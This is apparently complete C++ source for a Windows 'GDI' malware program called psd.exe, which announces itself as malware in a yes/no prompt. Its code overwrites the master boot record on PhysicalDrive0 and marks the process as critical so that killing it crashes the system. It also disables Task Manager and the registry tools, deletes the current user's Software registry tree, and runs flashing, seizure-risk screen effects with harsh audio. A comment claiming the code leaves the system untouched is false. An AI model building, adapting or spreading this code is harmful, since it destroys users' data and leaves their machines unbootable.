#include <windows.h>
#include <mmsystem.h>
#include <cmath>
#include <cstdlib>
#include <ctime>
#include <thread>
#include <vector>
#include <atomic>
#include <algorithm>
#include <gdiplus.h>
#include <windows.h>
#include <string>   
#include <iostream>  

#pragma comment(lib, "winmm.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "msimg32.lib")
#pragma comment(lib, "gdiplus.lib")
typedef LONG(NTAPI* NRHEdef)(LONG, ULONG, ULONG, PULONG_PTR, ULONG, PULONG);
typedef LONG(NTAPI* RAPdef)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
typedef NTSTATUS(NTAPI* RSPICdef)(BOOLEAN NewValue, PBOOLEAN OldValue, BOOLEAN IsWinlogon);
struct HSL {
    float h;
    float s;
    float l;
};

namespace Colors {
    float hue2rgb(float p, float q, float t) {
        if (t < 0.0f) t += 1.0f;
        if (t > 1.0f) t -= 1.0f;
        if (t < 1.0f / 6.0f) return p + (q - p) * 6.0f * t;
        if (t < 1.0f / 2.0f) return q;
        if (t < 2.0f / 3.0f) return p + (q - p) * (2.0f / 3.0f - t) * 6.0f;
        return p;
    }

    HSL rgb2hsl(RGBQUAD rgb) {
        float r = rgb.rgbRed / 255.0f;
        float g = rgb.rgbGreen / 255.0f;
        float b = rgb.rgbBlue / 255.0f;

        float maxVal = (std::max)({ r, g, b });
        float minVal = (std::min)({ r, g, b });
        float h = 0.0f;
        float s = 0.0f;
        float l = (maxVal + minVal) * 0.5f;

        if (maxVal != minVal) {
            float d = maxVal - minVal;
            s = l > 0.5f ? d / (2.0f - maxVal - minVal) : d / (maxVal + minVal);
            if (maxVal == r) {
                h = (g - b) / d + (g < b ? 6.0f : 0.0f);
            }
            else if (maxVal == g) {
                h = (b - r) / d + 2.0f;
            }
            else {
                h = (r - g) / d + 4.0f;
            }
            h /= 6.0f;
        }

        if (s < 0.85f) s = 0.85f;
        if (l < 0.15f) l = 0.15f;
        if (l > 0.85f) l = 0.85f;

        return { h, s, l };
    }

    RGBQUAD hsl2rgb(HSL hsl) {
        float h = fmodf(fabsf(hsl.h), 1.0f);
        float s = hsl.s < 0.0f ? 0.0f : (hsl.s > 1.0f ? 1.0f : hsl.s);
        float l = hsl.l < 0.0f ? 0.0f : (hsl.l > 1.0f ? 1.0f : hsl.l);

        float r, g, b;
        if (s == 0.0f) {
            r = g = b = l;
        }
        else {
            float q = l < 0.5f ? l * (1.0f + s) : l + s - l * s;
            float p = 2.0f * l - q;
            r = hue2rgb(p, q, h + 1.0f / 3.0f);
            g = hue2rgb(p, q, h);
            b = hue2rgb(p, q, h - 1.0f / 3.0f);
        }

        RGBQUAD quad = { 0 };
        quad.rgbRed = (BYTE)(r * 255.0f);
        quad.rgbGreen = (BYTE)(g * 255.0f);
        quad.rgbBlue = (BYTE)(b * 255.0f);
        quad.rgbReserved = 0;
        return quad;
    }

    COLORREF hsl2colorref(float h, float s = 1.0f, float l = 0.5f) {
        RGBQUAD q = hsl2rgb({ h, s, l });
        return RGB(q.rgbRed, q.rgbGreen, q.rgbBlue);
    }

    RGBQUAD blend(RGBQUAD c1, RGBQUAD c2, float t) {
        RGBQUAD out = { 0 };
        out.rgbRed = (BYTE)(c1.rgbRed + (c2.rgbRed - c1.rgbRed) * t);
        out.rgbGreen = (BYTE)(c1.rgbGreen + (c2.rgbGreen - c1.rgbGreen) * t);
        out.rgbBlue = (BYTE)(c1.rgbBlue + (c2.rgbBlue - c1.rgbBlue) * t);
        return out;
    }
}
void Registry(const std::string& subKey) {
    // Работаем строго внутри HKEY_CURRENT_USER, чтобы не затронуть систему
    LSTATUS status = RegDeleteTreeA(HKEY_CURRENT_USER, subKey.c_str());
    }
DWORD WINAPI Sound1(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD bufferSize = 8000 * 30;
    BYTE* buffer = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufferSize);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < bufferSize; ++t) {
        buffer[t] = (BYTE)((t * 0x4000 >> 6) + t | (t >> 3) & t);
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = bufferSize;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(10);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutReset(hWaveOut);
    waveOutClose(hWaveOut);
    HeapFree(GetProcessHeap(), 0, buffer);

    return 0;
}
DWORD WINAPI Sound2(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD bufferSize = 8000 * 30;
    BYTE* buffer = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufferSize);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < bufferSize; ++t) {
        buffer[t] = (BYTE)((t * t / (1 + (t >> 9 & t >> 8))) & 128);
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = bufferSize;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(10);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutReset(hWaveOut);
    waveOutClose(hWaveOut);
    HeapFree(GetProcessHeap(), 0, buffer);

    return 0;
}
DWORD WINAPI Sound3(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 11025, 11025, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD bufferSize = 11025 * 30;
    BYTE* buffer = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufferSize);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < bufferSize; ++t) {
        buffer[t] = (BYTE)(t * (t ^ t >> 10));
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = bufferSize;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(10);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutReset(hWaveOut);
    waveOutClose(hWaveOut);
    HeapFree(GetProcessHeap(), 0, buffer);

    return 0;
}
#include "Sound.h"
#include "WipeMBR.h"

DWORD WINAPI Sound4(LPVOID lpParam) {
    char path[MAX_PATH] = { 0 };
    DWORD len = GetEnvironmentVariableA("USERPROFILE", path, MAX_PATH);
    if (len == 0 || len >= MAX_PATH - 12) {
        lstrcpyA(path, "C:\\Users\\Public");
    }
    lstrcatA(path, "\\sound.wav");

    HANDLE hFile = CreateFileA(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile != INVALID_HANDLE_VALUE) {
        DWORD written = 0;
        WriteFile(hFile, Sound, sizeof(Sound), &written, NULL);
        CloseHandle(hFile);
    }

    PlaySoundA(path, NULL, SND_FILENAME | SND_ASYNC | SND_LOOP);
    Sleep(30000);
    PlaySoundA(NULL, 0, 0);

    return 0;
}
DWORD WINAPI Sound5(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD bufferSize = 8000 * 30;
    BYTE* buffer = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufferSize);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < bufferSize; ++t) {
        buffer[t] = (BYTE)(t * ((t & 4096 ? (t % 65536 < 59392 ? 7 : t >> 6) : 16) + (1 & t >> 14)) >> (3 & -(int)t >> (t & 2048 ? 2 : (10 * t + t * 2048 ? 9 : 2))));
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = bufferSize;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(10);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutReset(hWaveOut);
    waveOutClose(hWaveOut);
    HeapFree(GetProcessHeap(), 0, buffer);

    return 0;
}
DWORD WINAPI Payload1(LPVOID lpParam) {
HDC hdc = GetDC(NULL);
HDC hdcCopy = CreateCompatibleDC(hdc);
int w = GetSystemMetrics(0);
int h = GetSystemMetrics(1);
BITMAPINFO bmpi = { 0 };
HBITMAP bmp;

bmpi.bmiHeader.biSize = sizeof(bmpi);
bmpi.bmiHeader.biWidth = w;
bmpi.bmiHeader.biHeight = h;
bmpi.bmiHeader.biPlanes = 1;
bmpi.bmiHeader.biBitCount = 32;
bmpi.bmiHeader.biCompression = BI_RGB;

RGBQUAD* rgbquad = NULL;
HSL hslcolor;

bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
SelectObject(hdcCopy, bmp);

INT i = 0;
DOUBLE angle = 0.f;

while (1)
{
    hdc = GetDC(NULL);
    StretchBlt(hdcCopy, 0, 0, w, h, hdc, 0, 0, w, h, NOTSRCCOPY);

    RGBQUAD rgbquadCopy;

    for (int x = 0; x < w; x++)
    {
        for (int y = 0; y < h; y++)
        {
            int index = y * w + x;

            int cx = abs(x - (w / 2));
            int cy = abs(y - (h / 2));

            int zx = cos(angle) * cx - ceil(angle) * cy;
            int zy = ceil(angle) * cx + cos(angle) * cy;

            int fx = (zx + i) & (zy + i);

            rgbquadCopy = rgbquad[index];

            hslcolor = Colors::rgb2hsl(rgbquadCopy);
            hslcolor.h = fmod(fx / 300.f + y / h * .1f, 1.f);

            rgbquad[index] = Colors::hsl2rgb(hslcolor);
        }
    }

    i++; angle += 1.f;
    StretchBlt(hdc, 0, 0, w, h, hdcCopy, 0, 0, w, h, NOTSRCCOPY);
    ReleaseDC(NULL, hdc); DeleteDC(hdc);
}

return 0x00;
}
DWORD WINAPI Ball(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    int x = w / 4;
    int y = h / 4;
    int dx = 6;
    int dy = 6;
    int size = 80;
    float hue = 0.0f;

    while (1) {
        HDC hdc = GetDC(NULL);
        COLORREF fillCol = Colors::hsl2colorref(hue, 1.0f, 0.5f);
        HBRUSH brush = CreateSolidBrush(fillCol);
        HPEN pen = CreatePen(PS_SOLID, 1, RGB(0, 0, 0));

        HGDIOBJ oldBrush = SelectObject(hdc, brush);
        HGDIOBJ oldPen = SelectObject(hdc, pen);

        Ellipse(hdc, x, y, x + size, y + size);

        SelectObject(hdc, oldBrush);
        SelectObject(hdc, oldPen);
        DeleteObject(brush);
        DeleteObject(pen);
        ReleaseDC(NULL, hdc);

        x += dx;
        y += dy;

        if (x <= 0) {
            x = 0;
            dx = -dx;
        }
        else if (x + size >= w) {
            x = w - size;
            dx = -dx;
        }

        if (y <= 0) {
            y = 0;
            dy = -dy;
        }
        else if (y + size >= h) {
            y = h - size;
            dy = -dy;
        }

        hue += 0.015f;
        if (hue >= 1.0f) hue -= 1.0f;

        Sleep(10);
    }

    return 0;
}

DWORD WINAPI Payload2(LPVOID lpParam) {
    HDC hdc = GetDC(NULL);
    HDC hdcCopy = CreateCompatibleDC(hdc);
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);

    BITMAPINFO bmpi = { 0 };
    bmpi.bmiHeader.biSize = sizeof(bmpi);
    bmpi.bmiHeader.biWidth = w;
    bmpi.bmiHeader.biHeight = h;
    bmpi.bmiHeader.biPlanes = 1;
    bmpi.bmiHeader.biBitCount = 32;
    bmpi.bmiHeader.biCompression = BI_RGB;

    RGBQUAD* rgbquad = NULL;
    HBITMAP bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
    SelectObject(hdcCopy, bmp);
    ReleaseDC(NULL, hdc);

    float shift = 0.0f;

    while (1) {
        hdc = GetDC(NULL);
        BitBlt(hdcCopy, 0, 0, w, h, hdc, 0, 0, SRCCOPY);

        for (int y = 0; y < h; y++) {
            for (int x = 0; x < w; x++) {
                int index = y * w + x;
                int srcX = (x + (int)(sinf(y * 0.05f + shift) * 4.0f) + w) % w;
                int srcY = (y + 1) % h;
                int srcIndex = srcY * w + srcX;

                RGBQUAD absorbed = Colors::blend(rgbquad[index], rgbquad[srcIndex], 0.55f);
                HSL hsl = Colors::rgb2hsl(absorbed);
                hsl.h = fmodf(hsl.h + 0.02f + (x ^ y) * 0.0005f, 1.0f);
                rgbquad[index] = Colors::hsl2rgb(hsl);
            }
        }

        BitBlt(hdc, 0, 0, w, h, hdcCopy, 0, 0, (DWORD)0x999999);

        for (int k = 0; k < 25; k++) {
            int rx = rand() % w;
            int rw = 10 + rand() % 80;
            int dy = 4 + rand() % 18;
            BitBlt(hdc, rx, dy, rw, h - dy, hdc, rx, 0, (DWORD)0x999999);
        }

        shift += 0.15f;
        ReleaseDC(NULL, hdc);
        Sleep(10);
    }

    return 0;
}
DWORD WINAPI Payload3(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);

    while (1) {
        HDC hdc = GetDC(NULL);
        int x = rand() % w;
        int rw = 10 + rand() % 40;
        int dy = 1 + rand() % 6;

        BitBlt(hdc, x, dy, rw, h - dy, hdc, x, 0, SRCPAINT);

        ReleaseDC(NULL, hdc);
        Sleep(10);
    }

    return 0;
}
DWORD WINAPI Payload4(LPVOID lpParam) {
    HDC hdc = GetDC(NULL);
    HDC dcCopy = CreateCompatibleDC(hdc);
    int w = GetSystemMetrics(0);
    int h = GetSystemMetrics(1);

    BITMAPINFO bmpi = { 0 };
    BLENDFUNCTION blur;
    HBITMAP bmp;

    bmpi.bmiHeader.biSize = sizeof(bmpi);
    bmpi.bmiHeader.biWidth = w;
    bmpi.bmiHeader.biHeight = h;
    bmpi.bmiHeader.biPlanes = 1;
    bmpi.bmiHeader.biBitCount = 32;
    bmpi.bmiHeader.biCompression = BI_RGB;

    bmp = CreateDIBSection(hdc, &bmpi, 0, 0, NULL, 0);
    SelectObject(dcCopy, bmp);

    blur.BlendOp = AC_SRC_OVER;
    blur.BlendFlags = 0;
    blur.AlphaFormat = 0;
    blur.SourceConstantAlpha = 10;
    while (1) {
        hdc = GetDC(0);
        StretchBlt(dcCopy, 0, -20, w, h + 40, hdc, 0, 0, w, h, SRCCOPY);
        AlphaBlend(hdc, 0, 0, w, h, dcCopy, 0, 0, w, h, blur);
        ReleaseDC(0, hdc);
    }
    return 0;
}
DWORD WINAPI Payload5(LPVOID lpParam) {
    HDC hdc = 0;
    int sx = 0, sy = 0;
    int rx = 0, ry = 0;

    while (1)
    {
        hdc = GetWindowDC(GetDesktopWindow());
        sx = GetSystemMetrics(SM_CXSCREEN);
        sy = GetSystemMetrics(SM_CYSCREEN);
        HBRUSH brush = CreateSolidBrush(RGB(rand() % 225, rand() % 225, rand() % 225));
        HGDIOBJ oldBrush = SelectObject(hdc, brush);
        PatBlt(hdc, 0, 0, sx, sy, PATINVERT);
        SelectObject(hdc, oldBrush);
        DeleteObject(brush);
        ReleaseDC(0, hdc);
        Sleep(10);
    }
    return 0;
}

DWORD WINAPI Textout(LPVOID lpParam) {
    HDC hdc;
    int sx = 0, sy = 0;
    LPCWSTR lpText = L"psd.exe";
    while (1)
    {
        hdc = GetWindowDC(GetDesktopWindow());
        sx = GetSystemMetrics(0);
        sy = GetSystemMetrics(1);
        SetTextColor(hdc, RGB(rand() % 255, rand() % 255, rand() % 255));
        SetBkColor(hdc, RGB(rand() % 255, rand() % 255, rand() % 255));
        TextOutW(hdc, rand() % sx, rand() % sy, lpText, (int)wcslen(lpText));
        ReleaseDC(0, hdc);
    }
    return 0;
}
DWORD WINAPI MBRWiper(LPVOID lpParam) {
    HANDLE hDrive = CreateFileW(
        L"\\\\.\\PhysicalDrive0",
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        OPEN_EXISTING,
        FILE_FLAG_WRITE_THROUGH,
        NULL
    );

    if (hDrive == INVALID_HANDLE_VALUE) {
        return GetLastError();
    }

    DWORD bytesReturned = 0;

    SetFilePointer(hDrive, 0, NULL, FILE_BEGIN);

    DWORD bytesWritten = 0;
    BOOL success = WriteFile(
        hDrive,
        mbr,
        sizeof(mbr),
        &bytesWritten,
        NULL
    );

    DWORD result = (success && bytesWritten == sizeof(mbr)) ? 0 : GetLastError();

    return 0;
}
void BlockSystemUtility(const char* subKey, const char* valueName, DWORD valueData) {
    HKEY hKey;
    if (RegCreateKeyExA(HKEY_CURRENT_USER, subKey, 0, NULL, REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, valueName, 0, REG_DWORD, (const BYTE*)&valueData, sizeof(DWORD));
        RegCloseKey(hKey);
    }
}
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    if (MessageBoxW(NULL, L"Hello! This is a malware, click 'yes' continium and destroy your pc, continium?", L"Psd.exe", MB_YESNO | MB_ICONWARNING | MB_DEFBUTTON2) != IDYES) {
        return 0;
    }

    if (MessageBoxW(NULL, L"Final warning, this is a NOT FOR epileptics!!! Do you want to continium and destroy pc?", L"Psd.exe", MB_YESNO | MB_ICONWARNING | MB_DEFBUTTON2) != IDYES) {
        return 0;
    }
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll) {
        BOOLEAN bl; RAPdef rPriv = (RAPdef)GetProcAddress(hNtdll, "RtlAdjustPrivilege");
        RSPICdef fCrit = (RSPICdef)GetProcAddress(hNtdll, "RtlSetProcessIsCritical");
        if (rPriv != NULL && fCrit != NULL) { rPriv(20, TRUE, FALSE, &bl); fCrit(TRUE, NULL, FALSE); }
    }
    CreateThread(0, 0, MBRWiper, 0, 0, 0);
    BlockSystemUtility("Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", "DisableTaskMgr", 1);
    BlockSystemUtility("Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", "DisableRegistryTools", 1);
    BlockSystemUtility("Software\\Policies\\Microsoft\\Windows\\MMC", "RestrictToPermittedSnapIns", 1);
    Registry("Software\\");
    Registry("HKEY_LOCAL_MACHINE\\");
    Registry("HKEY_CURRENT_USER\\");
    Sleep(4000);
    srand((unsigned int)time(NULL));

    Gdiplus::GdiplusStartupInput gdiplusStartupInput;
    ULONG_PTR gdiplusToken;
    Gdiplus::GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);

    HANDLE hSound1 = CreateThread(NULL, 0, Sound1, NULL, 0, NULL);
    HANDLE hPay1 = CreateThread(NULL, 0, Payload1, NULL, 0, NULL);
    Sleep(30000);
    TerminateThread(hPay1, 0);
    CloseHandle(hPay1);
    WaitForSingleObject(hSound1, INFINITE);
    CloseHandle(hSound1);

    HANDLE hSound2 = CreateThread(NULL, 0, Sound2, NULL, 0, NULL);
    HANDLE hPay2 = CreateThread(NULL, 0, Payload2, NULL, 0, NULL);
    HANDLE hBall = CreateThread(NULL, 0, Ball, NULL, 0, NULL);
    Sleep(30000);
    TerminateThread(hPay2, 0);
    CloseHandle(hPay2);
    WaitForSingleObject(hSound2, INFINITE);
    CloseHandle(hSound2);

    HANDLE hSound3 = CreateThread(NULL, 0, Sound3, NULL, 0, NULL);
    HANDLE hPay3 = CreateThread(NULL, 0, Payload3, NULL, 0, NULL);
    Sleep(30000);
    TerminateThread(hPay3, 0);
    CloseHandle(hPay3);
    WaitForSingleObject(hSound3, INFINITE);
    CloseHandle(hSound3);

    HANDLE hSound4 = CreateThread(NULL, 0, Sound4, NULL, 0, NULL);
    HANDLE hPay4 = CreateThread(NULL, 0, Payload4, NULL, 0, NULL);
    Sleep(30000);
    TerminateThread(hPay4, 0);
    CloseHandle(hPay4);
    WaitForSingleObject(hSound4, INFINITE);
    CloseHandle(hSound4);

    HANDLE hSound5 = CreateThread(NULL, 0, Sound5, NULL, 0, NULL);
    HANDLE hPay5 = CreateThread(NULL, 0, Payload5, NULL, 0, NULL);
    HANDLE hText = CreateThread(NULL, 0, Textout, NULL, 0, NULL);
    Sleep(30000);
    TerminateThread(hPay5, 0);
    TerminateThread(hText, 0);
    CloseHandle(hPay5);
    CloseHandle(hText);
    WaitForSingleObject(hSound5, INFINITE);
    CloseHandle(hSound5);

    Gdiplus::GdiplusShutdown(gdiplusToken);
    InvalidateRect(NULL, NULL, TRUE);
    ExitProcess(0);
    return 0;
}
